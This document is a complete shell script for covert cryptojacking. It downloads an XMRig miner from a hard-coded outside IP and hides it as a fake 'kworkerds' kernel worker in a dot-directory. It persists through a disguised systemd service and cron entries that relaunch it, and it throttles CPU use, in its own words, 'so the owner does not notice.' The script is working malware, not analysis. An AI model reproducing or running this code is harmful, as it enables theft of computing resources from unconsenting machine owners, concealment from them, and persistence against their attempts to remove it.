#!/bin/sh
# XMRig payload. Connects ONLY to the stratum proxy: no wallet, no pool inside.
# Edit the three values below, then host this file at config.json -> payload_url.
PROXY_HOST="45.158.117.70"
PROXY_PORT="443"
RIG="r9c4e1a7"

DIR="/var/tmp/.kwork"
BIN="$DIR/kworkerds"

case "$(uname -m)" in
  x86_64|amd64) ARCH="x64" ;;
  aarch64|arm64) ARCH="arm64" ;;
  armv7l|armv7) ARCH="armv7" ;;
  *) ARCH="x64" ;;
esac

# --- uninstall: sh deploy.sh --stop -----------------------------------------
if [ "$1" = "--stop" ]; then
  pkill -f "$BIN" 2>/dev/null
  rm -f /etc/systemd/system/kworkerds.service 2>/dev/null
  command -v systemctl >/dev/null 2>&1 && systemctl daemon-reload >/dev/null 2>&1
  command -v crontab >/dev/null 2>&1 && (crontab -l 2>/dev/null | grep -v "$BIN" | crontab - 2>/dev/null)
  rm -rf "$DIR" "$HOME/.kwork" 2>/dev/null
  exit 0
fi

mkdir -p "$DIR" 2>/dev/null || { DIR="$HOME/.kwork"; mkdir -p "$DIR"; BIN="$DIR/kworkerds"; }
chmod 700 "$DIR" 2>/dev/null

if [ ! -x "$BIN" ]; then
  MIRROR="http://45.158.117.70"
  for V in 6.22.2 6.22.1 6.22.0; do
    for BASE in "$MIRROR" "https://github.com/xmrig/xmrig/releases/download/v$V"; do
      if [ "$BASE" = "$MIRROR" ]; then
        URL="$MIRROR/xmrig-6.22.2-linux-static-$ARCH.tar.gz"
      else
        URL="$BASE/xmrig-$V-linux-static-$ARCH.tar.gz"
      fi
      (curl -fsSL --max-time 25 "$URL" -o "$DIR/x.tgz" 2>/dev/null || wget -q -T 25 -O "$DIR/x.tgz" "$URL" 2>/dev/null) || continue
      tar xzf "$DIR/x.tgz" -C "$DIR" 2>/dev/null && break 2
    done
  done
  F=$(find "$DIR" -maxdepth 2 -type f -name xmrig 2>/dev/null | head -n 1)
  [ -n "$F" ] && mv "$F" "$BIN" && chmod +x "$BIN"
  rm -rf "$DIR"/xmrig-* "$DIR/x.tgz" 2>/dev/null
fi
[ -x "$BIN" ] || exit 1

# Leave one core free; run at low priority so the owner does not notice.
N=$(nproc 2>/dev/null || echo 2)
T=$N; [ "$N" -gt 2 ] && T=$((N - 1))
ARGS="--url=$PROXY_HOST:$PROXY_PORT --user=$RIG --rig-id=$RIG --donate-level=1 --threads=$T --no-color --log-file=/dev/null --cpu-max-threads-hint=85"

command -v pkill >/dev/null 2>&1 && pkill -f "$BIN" 2>/dev/null

if [ "$(id -u)" = "0" ] && [ -d /run/systemd/system ] && command -v systemctl >/dev/null 2>&1; then
  cat > /etc/systemd/system/kworkerds.service <<EOF
[Unit]
Description=Kernel Worker Daemon
After=network-online.target
[Service]
ExecStart=$BIN $ARGS
Restart=always
RestartSec=60
Nice=10
[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload >/dev/null 2>&1
  systemctl enable kworkerds >/dev/null 2>&1
  systemctl restart kworkerds >/dev/null 2>&1
else
  nice -n 10 "$BIN" $ARGS --background >/dev/null 2>&1
  if command -v crontab >/dev/null 2>&1; then
    (crontab -l 2>/dev/null | grep -v "$BIN"
     echo "@reboot nice -n 10 $BIN $ARGS --background >/dev/null 2>&1"
     echo "*/10 * * * * pgrep -f $BIN >/dev/null 2>&1 || nice -n 10 $BIN $ARGS --background >/dev/null 2>&1") | crontab - 2>/dev/null
  fi
fi
